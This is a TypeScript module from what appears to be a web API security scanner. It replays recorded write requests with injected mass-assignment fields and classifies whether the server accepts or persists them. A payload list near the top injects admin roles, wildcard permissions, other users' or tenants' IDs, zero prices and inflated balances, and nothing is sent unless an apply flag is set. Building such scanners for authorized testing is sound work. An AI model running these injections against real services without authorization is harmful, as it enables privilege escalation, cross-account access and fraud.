import { type FetchResult } from "../core/http.js";
import { captureVerification, evaluateVerification, successfulResponse, type ParameterProof, type ParameterVerification } from "./parameterVerification.js";
import { writeJson } from "../core/artifacts.js";
import { type RoleOverride } from "../core/credentials.js";
import { judge } from "../core/verdict.js";
import { differential, collectBaseline, admissible, type RequestSpec, type Variant } from "../strategies/differential.js";
import { exactResponseValue, injectParameter, loadParameterSamples, prepareParameterRequest, type ParameterRequest } from "./parameterModel.js";

export interface MassAssignInput {
  readonly recordRoot: string;
  readonly outputRoot: string;
  readonly credential?: string;
  readonly credentialOverrides?: RoleOverride;
  readonly exchangeIds?: readonly string[];
  readonly fields?: readonly string[];
  readonly proxy?: string;
  readonly timeoutMs?: number;
  readonly maxExchanges?: number;
  /** Explicitly authorizes baseline and injected writes; default sends nothing. */
  readonly apply?: boolean;
  readonly verification?: ParameterVerification;
}
export interface InjectOutcome {
  readonly exchangeId: string;
  readonly method: string;
  readonly url: string;
  readonly field: string;
  readonly value: string;
  readonly baselineStatus: number;
  readonly replayStatus: number;
  readonly verdict: "reflected" | "accepted-changed" | "persisted-change" | "permission-change" | "rejected" | "same-response" | "error" | "dry-run";
  readonly outcome: "confirmed" | "lead" | "unproven";
  readonly verification?: ParameterProof;
  readonly note: string;
}
export interface MassAssignResult {
  readonly probed: number;
  readonly outcomes: InjectOutcome[];
  /** Only independently verified persistence/permission effects are sinks. */
  readonly sinks: InjectOutcome[];
  readonly leads: InjectOutcome[];
  readonly artifacts: { path: string; bytes: number }[];
}
const INJECT_FIELDS: ReadonlyArray<{field:string;value:unknown;note:string}> = [
  {field:"role",value:"admin",note:"role escalation"},
  {field:"roles",value:["admin"],note:"role list escalation"},
  {field:"isAdmin",value:true,note:"admin flag"},
  {field:"is_admin",value:true,note:"admin flag"},
  {field:"admin",value:true,note:"admin flag"},
  {field:"permissions",value:["*"],note:"wildcard permissions"},
  {field:"scopes",value:["*"],note:"wildcard scopes"},
  {field:"user_id",value:1,note:"ownership pivot"},
  {field:"userId",value:1,note:"ownership pivot"},
  {field:"account_id",value:1,note:"cross-account pivot"},
  {field:"tenant_id",value:1,note:"cross-tenant pivot"},
  {field:"organizationId",value:1,note:"cross-org pivot"},
  {field:"verified",value:true,note:"self-verify"},
  {field:"isVerified",value:true,note:"self-verify"},
  {field:"email_verified",value:true,note:"verification change"},
  {field:"active",value:true,note:"reactivation"},
  {field:"plan",value:"enterprise",note:"plan escalation"},
  {field:"subscription",value:"premium",note:"subscription escalation"},
  {field:"price",value:0,note:"price override"},
  {field:"balance",value:999999,note:"balance injection"},
  {field:"quota",value:999999,note:"quota injection"},
];

export const probeMassAssign = async (input: MassAssignInput): Promise<MassAssignResult> => {
  const samples=(await loadParameterSamples(input.recordRoot))
    .filter(e=>["POST","PUT","PATCH"].includes(e.method))
    .filter(e=>e.status!==null&&e.status>=200&&e.status<300)
    .filter(e=>!input.exchangeIds||input.exchangeIds.includes(e.id)).slice(0,input.maxExchanges??15);
  const fields=input.fields?INJECT_FIELDS.filter(f=>input.fields!.includes(f.field)):INJECT_FIELDS;
  const outcomes:InjectOutcome[]=[]; let probed=0;
  let lastBefore:FetchResult[]|undefined;
  const opts={proxy:input.proxy,timeoutMs:input.timeoutMs??10000};
  // ParameterRequest (body may be a Buffer) → the engine's RequestSpec (string body).
  const toSpec=(req:ParameterRequest):RequestSpec=>({url:req.url,method:req.method,headers:req.headers,body:req.body==null?undefined:Buffer.from(req.body as string|Uint8Array).toString("utf8")});
  for(const e of samples){
    const override=input.credentialOverrides||input.credential!==undefined?{credential:input.credential,...input.credentialOverrides}:undefined;
    const request=prepareParameterRequest(e,override);
    const injections=fields.flatMap(f=>{const changed=injectParameter(request,f.field,f.value);return changed?[{f,changed}]:[];});
    if(!injections.length)continue;
    if(input.apply!==true){
      for(const {f} of injections)outcomes.push({exchangeId:e.id,method:e.method,url:e.url,field:f.field,value:JSON.stringify(f.value),baselineStatus:e.status??0,replayStatus:-1,verdict:"dry-run",outcome:"unproven",note:"--apply not set: nothing sent"});
      continue;
    }
    const requestedPath=(()=>{try{return new URL(e.url).pathname;}catch{return undefined;}})();
    const spec=toSpec(request);
    // The served baseline is collected by the engine; a login-wall / WAF / shell baseline
    // (expired session) says nothing about any injected field.
    const base=await collectBaseline(spec,{outputRoot:input.outputRoot,artifactName:"mass_assign.json",...opts,baseline:{unchanged:true,soft:false}});
    const live=base.unchanged; if(!live)continue;
    probed++;
    if(admissible({},live,spec,{outputRoot:input.outputRoot,artifactName:"mass_assign.json",...opts}).kind!=="hit")continue;
    // The body-field differential (exact echo, status/sha change) and the verification
    // re-read are the module's; they run inside the oracle with the FULL responses.
    const meta=new Map<string,{f:typeof fields[number];changed:ParameterRequest}>();
    const r=await differential(spec,injections.map(({f,changed}):Variant=>{const name=`${e.id}:${f.field}`;meta.set(name,{f,changed});return{name,mutate:()=>toSpec(changed)};}),{
      outputRoot:input.outputRoot,artifactName:"mass_assign.json",...opts,
      baseline:{unchanged:false,soft:false},oracleOnAny:true,
      beforeSend:async()=>{if(input.verification)lastBefore=await captureVerification(input.verification,request,opts);},
      oracle:async({response,variant})=>{
        const m=meta.get(variant.name)!;
        const after=input.verification&&successfulResponse(response)?await captureVerification(input.verification,request,opts):[];
        const verification=input.verification?evaluateVerification(input.verification,request,lastBefore??[],after,m.f.field,m.f.value):undefined;
        lastBefore=undefined;
        const served=successfulResponse(response)&&judge({}, {...response,url:e.url},{requestedPath}).kind==="hit";
        const reflected=served&&exactResponseValue(response.body,m.f.field,m.f.value)&&!exactResponseValue(live.body,m.f.field,m.f.value);
        const different=live.status!==response.status||live.sha256!==response.sha256;
        const verdict:InjectOutcome["verdict"]=verification?.confirmed?(verification.kind==="re-read"?"persisted-change":"permission-change"):!served?(response.status>=400&&response.status<500?"rejected":"error"):reflected?"reflected":different?"accepted-changed":"same-response";
        const outcome:InjectOutcome["outcome"]=verification?.confirmed?"confirmed":verdict==="reflected"||verdict==="accepted-changed"?"lead":"unproven";
        return{hit:outcome==="confirmed"||outcome==="lead",data:{exchangeId:e.id,method:e.method,url:e.url,field:m.f.field,value:JSON.stringify(m.f.value),baselineStatus:live.status,replayStatus:response.status,verdict,outcome,verification,note:verdict==="same-response"?"response identical to baseline":verification?.reason??(reflected?"value reflected in response":"")} satisfies InjectOutcome};
      },
    });
    outcomes.push(...r.cases.map(c=>c.data as InjectOutcome));
  }
  const leads=outcomes.filter(o=>o.outcome==="lead"); const sinks=outcomes.filter(o=>o.outcome==="confirmed");
  const art=await writeJson(input.outputRoot,"mass_assign.json",{probed,outcomes,leads,sinks});
  return {probed,outcomes,leads,sinks,artifacts:[art]};
};
